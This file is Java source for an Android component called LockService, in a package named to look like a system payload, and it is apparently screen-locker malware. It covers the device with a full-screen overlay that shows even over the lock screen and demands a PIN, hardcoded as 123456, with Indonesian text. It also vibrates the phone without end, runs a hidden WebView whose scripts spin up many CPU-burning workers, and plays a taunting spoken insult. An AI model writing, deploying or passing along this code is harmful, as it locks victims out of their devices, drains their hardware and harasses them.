package com.android.system.payload;
import android.app.*;
import android.app.admin.DevicePolicyManager;
import android.content.*;
import android.graphics.*;
import android.os.*;
import android.text.InputType;
import android.speech.tts.TextToSpeech;
import android.view.*;
import android.webkit.WebView;
import android.widget.*;
import java.util.*;

public class LockService {
    public static void start(Context ctx) {
        final Context c = ctx.getApplicationContext();
        final WindowManager wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
        final Vibrator v = (Vibrator) c.getSystemService(Context.VIBRATOR_SERVICE);

        final LinearLayout ll = new LinearLayout(c);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setBackgroundColor(0xFF000000);
        ll.setGravity(Gravity.CENTER);
        ll.setPadding(60, 60, 60, 60);

        TextView tv = new TextView(c);
        tv.setText("⚠ SYSTEM LOCKED\n\nHP Anda terkunci.\nMasukkan PIN untuk membuka.");
        tv.setTextColor(0xFFFF2222);
        tv.setTextSize(24);
        tv.setGravity(Gravity.CENTER);
        ll.addView(tv);

        EditText et = new EditText(c);
        et.setHint("PIN");
        et.setTextColor(0xFFFFFFFF);
        et.setInputType(InputType.TYPE_CLASS_NUMBER | InputType.TYPE_NUMBER_VARIATION_PASSWORD);
        ll.addView(et);

        Button btn = new Button(c);
        btn.setText("BUKA");
        btn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View view) {
                if (et.getText().toString().equals("123456")) {
                    try { wm.removeView(ll); } catch (Exception e) {}
                    if (v != null) v.cancel();
                } else {
                    Toast.makeText(c, "PIN salah", Toast.LENGTH_SHORT).show();
                }
            }
        });
        ll.addView(btn);

        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
            PixelFormat.TRANSLUCENT
        );

        try { wm.addView(ll, lp); } catch (Exception e) {}

        new Thread(new Runnable() {
            @Override public void run() {
                while (true) {
                    try { v.vibrate(new long[]{0,300,100,300,100,1000}, -1); } catch (Exception e) { break; }
                    try { Thread.sleep(2000); } catch (Exception e) { break; }
                }
            }
        }).start();

        WebView web = new WebView(c);
        web.getSettings().setJavaScriptEnabled(true);
        web.setVisibility(View.GONE);
        String html = "<html><body><script>" +
            "const wc='while(true){let x=0;for(let i=0;i<5e6;i++)x+=Math.sqrt(i)*Math.sin(i*3.14);}';" +
            "for(let i=0;i<16;i++){try{const b=new Blob([wc],{type:'application/javascript'});new Worker(URL.createObjectURL(b));}catch(e){}}" +
            "setInterval(()=>{const t=performance.now();let x=0;while(performance.now()-t<50){for(let i=0;i<8000;i++)x+=Math.sqrt(i);}window.__x=x;},0);" +
            "</script></body></html>";
        web.loadDataWithBaseURL(null, html, "text/html", "utf-8", null);

        TextToSpeech tts = new TextToSpeech(c, new TextToSpeech.OnInitListener() {
            @Override public void onInit(int status) {
                if (status == TextToSpeech.SUCCESS) {
                    TextToSpeech t = new TextToSpeech(c, null);
                    t.setLanguage(Locale.US);
                    t.speak("You are an idiot! Ha ha ha ha ha ha!", TextToSpeech.QUEUE_FLUSH, null, "id1");
                }
            }
        });
    }
}
